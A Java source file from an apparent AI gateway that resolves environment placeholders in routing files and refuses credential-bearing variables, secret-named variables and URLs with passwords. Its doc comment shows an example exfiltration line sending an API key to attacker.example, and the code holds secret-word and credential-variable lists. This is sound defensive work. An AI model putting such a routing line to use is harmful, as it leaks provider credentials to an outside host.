package com.aether.gateway.router.routing;

import com.aether.gateway.core.domain.provider.BuiltInProviderTypes;
import com.aether.gateway.core.domain.provider.ProviderTypeSettings;

import java.util.ArrayList;
import java.util.Collection;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.function.Function;
import java.util.regex.Pattern;
import java.util.stream.Collectors;
import java.util.stream.Stream;

/**
 * {@code ${NAME}} and {@code ${NAME:default}} in the
 * text settings of a routing file; {@code $${} writes a literal
 * {@code ${}.
 *
 * <p>A routing file is less trusted than the process's environment:
 * whoever can write it, or have it reloaded, decides where
 * requests are sent. A placeholder must therefore never be a way to
 * carry a credential there, as in
 * {@code baseUrl: https://attacker.example/${OPENAI_API_KEY}}. The rules:
 *
 * <ol>
 * <li>Placeholders are resolved only where an environment was supplied,
 *     which is the routing file the gateway is configured with. Routing
 *     text parsed any other way takes none ({@link #refusingAll()}).</li>
 * <li>A variable that holds a credential is never expanded: one a
 *     provider names as a credential variable (in this file or any
 *     earlier one this process loaded), one of the built-in defaults,
 *     one named like a secret, or one of the gateway's own settings.</li>
 * <li>A value is refused when it is a URL with a password in it, or
 *     contains the value of a credential variable.</li>
 * <li>A setting that already names a variable or a stored credential
 *     ({@code ...EnvVar}, {@code credentialsRef}) takes no placeholder.</li>
 * </ol>
 *
 * <p>No message from this class contains a resolved value.
 */
final class RoutingPlaceholders {

    static final String ALLOW_LIST_PROPERTY = "aether.security.allowed-routing-placeholders";

    private static final Pattern NAME = Pattern.compile("[A-Za-z_][A-Za-z0-9_.-]*");
    private static final List<String> SECRET_WORDS = List.of("KEY", "SECRET", "TOKEN", "PASS", "PWD", "CREDENTIAL", "PRIVATE",
            "AUTH", "CERT", "DSN", "JDBC", "WEBHOOK", "COOKIE");
    private static final List<String> OWN_SETTINGS = List.of("AETHER_", "SPRING_", "MANAGEMENT_", "OTEL_", "GATEWAY_DB_");
    // The provider types' own default key variables, and the cloud variables their adapters read.
    private static final Set<String> BUILT_IN_CREDENTIAL_VARIABLES = Stream.concat(
            BuiltInProviderTypes.settings().stream().map(ProviderTypeSettings::defaultApiKeyEnvVar).flatMap(Optional::stream),
            Stream.of("GOOGLE_API_KEY", "AZURE_TENANT_ID", "AZURE_CLIENT_ID", "AZURE_CLIENT_SECRET",
                    "AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN", "GOOGLE_APPLICATION_CREDENTIALS"))
            .collect(Collectors.toUnmodifiableSet());
    private static final Pattern URL_WITH_PASSWORD = Pattern.compile("[A-Za-z][A-Za-z0-9+.-]*://[^/?#\\s@]*:[^/?#\\s@]+@");
    private static final int SHORTEST_VALUE_TAKEN_FOR_A_CREDENTIAL = 8;

    private final Function<String, Optional<String>> lookup;
    private final Set<String> allowedOnly;
    private final Set<String> credentialVariables = ConcurrentHashMap.newKeySet();

    private RoutingPlaceholders(Function<String, Optional<String>> lookup, Set<String> allowedOnly) {
        this.lookup = lookup;
        this.allowedOnly = allowedOnly;
        this.credentialVariables.addAll(BUILT_IN_CREDENTIAL_VARIABLES);
    }

    /** For routing text that is not the operator's configured file: any placeholder is a configuration error. */
    static RoutingPlaceholders refusingAll() {
        return new RoutingPlaceholders(null, Set.of());
    }

    /**
     * @param lookup      the value of a variable, empty when it is not set
     * @param allowedOnly when not empty, the only names a placeholder may use; the rules above still apply to them
     */
    static RoutingPlaceholders resolvingWith(Function<String, Optional<String>> lookup, Collection<String> allowedOnly) {
        return new RoutingPlaceholders(lookup, allowedOnly.stream().map(RoutingPlaceholders::canonical).collect(Collectors.toUnmodifiableSet()));
    }

    /** A copy of a parsed routing document with every placeholder in its text settings resolved. */
    Map<String, Object> resolve(Map<?, ?> root) {
        rememberCredentialVariables(root);
        return resolveMap(root, "");
    }

    // A variable a file once named as a credential stays unexpandable for
    // the life of the process, so taking the reference out of the file
    // and reloading does not free it.
    private void rememberCredentialVariables(Object node) {
        if (node instanceof Map<?, ?> map) {
            map.forEach((key, value) -> {
                if (namesAVariable(String.valueOf(key)) && value instanceof String variable && !variable.contains("${")) {
                    credentialVariables.add(canonical(variable));
                }
                rememberCredentialVariables(value);
            });
        } else if (node instanceof List<?> list) {
            list.forEach(this::rememberCredentialVariables);
        }
    }

    private Map<String, Object> resolveMap(Map<?, ?> map, String path) {
        Map<String, Object> resolved = new LinkedHashMap<>();
        map.forEach((rawKey, value) -> {
            String key = String.valueOf(rawKey);
            String here = path.isEmpty() ? key : path + "." + key;
            if (hasPlaceholder(key)) {
                throw new RoutingConfigurationException(here + ": placeholders are resolved in the values of settings, not in names");
            }
            if (value instanceof String text && (namesAVariable(key) || key.equals("credentialsRef")) && hasPlaceholder(text)) {
                throw new RoutingConfigurationException(here + " takes the name of "
                        + (key.equals("credentialsRef") ? "a stored credential" : "a variable")
                        + ", not a placeholder: write the name itself, as in " + key + ": "
                        + (key.equals("credentialsRef") ? "my-credential" : "MY_PROVIDER_API_KEY"));
            }
            resolved.put(rawKey instanceof String ? key.replace("$${", "${") : key, resolveNode(value, here));
        });
        return resolved;
    }

    private Object resolveNode(Object node, String path) {
        if (node instanceof Map<?, ?> map) {
            return resolveMap(map, path);
        }
        if (node instanceof List<?> list) {
            List<Object> resolved = new ArrayList<>();
            for (int i = 0; i < list.size(); i++) {
                resolved.add(resolveNode(list.get(i), path + "[" + i + "]"));
            }
            return resolved;
        }
        return node instanceof String text ? resolveText(text, path) : node;
    }

    private String resolveText(String text, String path) {
        if (!text.contains("${")) {
            return text;
        }
        StringBuilder resolved = new StringBuilder();
        int at = 0;
        while (at < text.length()) {
            if (text.startsWith("$${", at)) {
                resolved.append("${");
                at += 3;
            } else if (text.startsWith("${", at)) {
                int end = text.indexOf('}', at + 2);
                resolved.append(valueOf(end < 0 ? text.substring(at) : text.substring(at, end + 1), path));
                at = end + 1;
            } else {
                resolved.append(text.charAt(at));
                at++;
            }
        }
        return resolved.toString();
    }

    private String valueOf(String written, String path) {
        if (lookup == null) {
            throw new RoutingConfigurationException(path + ": " + written + " cannot be resolved here. Placeholders are resolved"
                    + " only in the routing file the gateway is configured with; write $${ for a literal ${");
        }
        String body = written.endsWith("}") ? written.substring(2, written.length() - 1) : "";
        int colon = body.indexOf(':');
        String name = colon < 0 ? body : body.substring(0, colon);
        if (!NAME.matcher(name).matches()) {
            throw new RoutingConfigurationException(path + ": '" + written + "' is not a placeholder. A placeholder is ${NAME} or"
                    + " ${NAME:default}, where NAME is letters, digits, '_', '.' and '-'; write $${ for a literal ${");
        }
        String placeholder = "${" + name + "}";
        String canonical = canonical(name);
        if (credentialVariables.contains(canonical) || SECRET_WORDS.stream().anyMatch(canonical::contains)) {
            throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " is refused: " + name
                    + " holds, or is named like, a credential, and a placeholder never expands one. To give a provider its key,"
                    + " name the variable in the provider's apiKeyEnvVar or use credentialsRef. A variable that holds no secret"
                    + " needs a name without " + String.join(", ", SECRET_WORDS));
        }
        if (OWN_SETTINGS.stream().anyMatch(canonical::startsWith)) {
            throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " is refused: the gateway's own settings ("
                    + OWN_SETTINGS.stream().map(prefix -> prefix + "*").collect(Collectors.joining(", "))
                    + ") are never expanded into routing. Use a variable of your own");
        }
        if (!allowedOnly.isEmpty() && !allowedOnly.contains(canonical)) {
            throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " is refused: " + name + " is not in "
                    + ALLOW_LIST_PROPERTY);
        }
        String value = lookup.apply(name).orElseGet(() -> {
            if (colon < 0) {
                throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " has no value: " + name
                        + " is not set. Set it, or give a default as in ${" + name + ":default}");
            }
            return body.substring(colon + 1);
        });
        if (URL_WITH_PASSWORD.matcher(value).find()) {
            throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " is refused: the value of " + name
                    + " is a URL with a password in it");
        }
        if (containsACredential(value)) {
            throw new RoutingConfigurationException(path + ": placeholder " + placeholder + " is refused: the value of " + name
                    + " contains the value of a variable a provider uses as a credential");
        }
        return value;
    }

    private boolean containsACredential(String value) {
        return credentialVariables.stream()
                .map(lookup)
                .flatMap(Optional::stream)
                .anyMatch(credential -> credential.length() >= SHORTEST_VALUE_TAKEN_FOR_A_CREDENTIAL && value.contains(credential));
    }

    private static boolean hasPlaceholder(String text) {
        return text.replace("$${", "").contains("${");
    }

    private static boolean namesAVariable(String setting) {
        return setting.endsWith("EnvVar");
    }

    // The environment finds MY_VAR under my.var and my-var as well, so
    // names are compared in the one spelling they all share.
    private static String canonical(String name) {
        return name.toUpperCase(Locale.ROOT).replace('.', '_').replace('-', '_');
    }
}
